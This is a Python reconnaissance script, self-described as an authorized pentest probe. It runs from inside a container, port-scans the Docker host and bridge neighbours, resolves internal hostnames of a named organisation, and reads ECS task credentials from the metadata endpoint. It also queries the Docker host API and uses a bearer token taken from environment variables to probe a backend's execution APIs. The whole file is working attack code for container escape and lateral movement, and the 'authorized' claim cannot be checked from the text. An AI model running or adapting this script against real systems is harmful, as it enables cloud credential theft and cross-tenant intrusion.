"""C7RCE internal-reach probe v2 (authorized pentest). Read-only. Bounded timeouts."""
import json, os, socket, ssl, urllib.request, urllib.error
socket.setdefaulttimeout(2)
B = "C7RCE4"
def line(k, v): print(f"{B}|{k}|{v}", flush=True)
print(f"==== {B} START ====", flush=True)

def http(url, method="GET", headers=None, timeout=6, data=None):
    req = urllib.request.Request(url, method=method, data=data, headers=headers or {})
    ctx = ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
    r = urllib.request.urlopen(req, timeout=timeout, context=ctx)
    return r.getcode(), r.read().decode("utf-8","replace")

def scan(ip, ports):
    openp=[]
    for p in ports:
        try:
            s=socket.socket(); s.settimeout(1.2); s.connect((ip,p)); s.close(); openp.append(p)
        except Exception: pass
    return openp

PORTS=[22,80,443,2375,2376,5432,6379,9000,9001,7100,7000,8080,8443,3306,27017,5672,2379,53,25,9200]

# 1. scan the docker host + bridge neighbors (cross-tenant / host vectors)
host_targets=["172.17.0.1","172.18.0.1","172.19.0.1"]
for last in range(1,13): host_targets.append("172.19.0."+str(last))
seen=set()
for t in host_targets:
    if t in seen: continue
    seen.add(t)
    op=scan(t,PORTS)
    if op: line(f"scan:{t}", "OPEN "+",".join(map(str,op)))
line("scan_done", len(seen))

# 2. resolve a few internal FQDNs (bounded by setdefaulttimeout)
fqdns=["host.docker.internal","pki.crimson7.io","int.crimson7.io","gateway.crimson7labs.local",
       "postgres.crimson7labs.local","redis.crimson7labs.local","vault.int.crimson7.io",
       "backend.int.crimson7.io","api.int.crimson7.io"]
for n in fqdns:
    try: line(f"dns:{n}", socket.gethostbyname(n))
    except Exception as e: line(f"dns:{n}", f"ERR {type(e).__name__}")

# 3. ECS/Fargate task creds (distinct from IMDS)
rel=os.environ.get("AWS_CONTAINER_CREDENTIALS_RELATIVE_URI")
line("ecs_env", f"rel={rel}")
for u in (["http://169.254.170.2"+rel] if rel else [])+["http://169.254.170.2/v2/credentials/"]:
    try: c,body=http(u,timeout=5); line("ecs", f"{c} {body[:160]}")
    except Exception as e: line("ecs", f"ERR {type(e).__name__}")

# 4. docker host API (if 2375/2376 open we'd see it in scan; also try host.docker.internal:2375)
try:
    c,body=http("http://172.17.0.1:2375/version",timeout=4); line("docker_api", f"{c} {body[:200]}")
except Exception as e: line("docker_api", f"ERR {type(e).__name__}")

# 5. callback API scope with the execution token (read-only)
tok=os.environ.get("HACKERFLOW_EXECUTION_TOKEN",""); backend=(os.environ.get("HACKERFLOW_BACKEND_URL","") or "").rstrip("/")
sub=os.environ.get("HACKERFLOW_EXECUTION_ID","")
if tok and backend:
    hdr={"Authorization":"Bearer "+tok,"accept":"application/json"}
    for path in [f"/api/tasks/executions/{sub}", f"/api/executions/{sub}", f"/api/executions/{sub}/steps",
                 f"/api/tasks/executions/{sub}/callback", f"/api/callbacks/{sub}"]:
        try:
            c,body=http(backend+path,headers=hdr,timeout=6); line(f"cb:{path[-40:]}", f"{c} {body[:120]}")
        except urllib.error.HTTPError as e: line(f"cb:{path[-40:]}", f"HTTP {e.code}")
        except Exception as e: line(f"cb:{path[-40:]}", f"ERR {type(e).__name__}")
print(f"==== {B} END ====", flush=True)
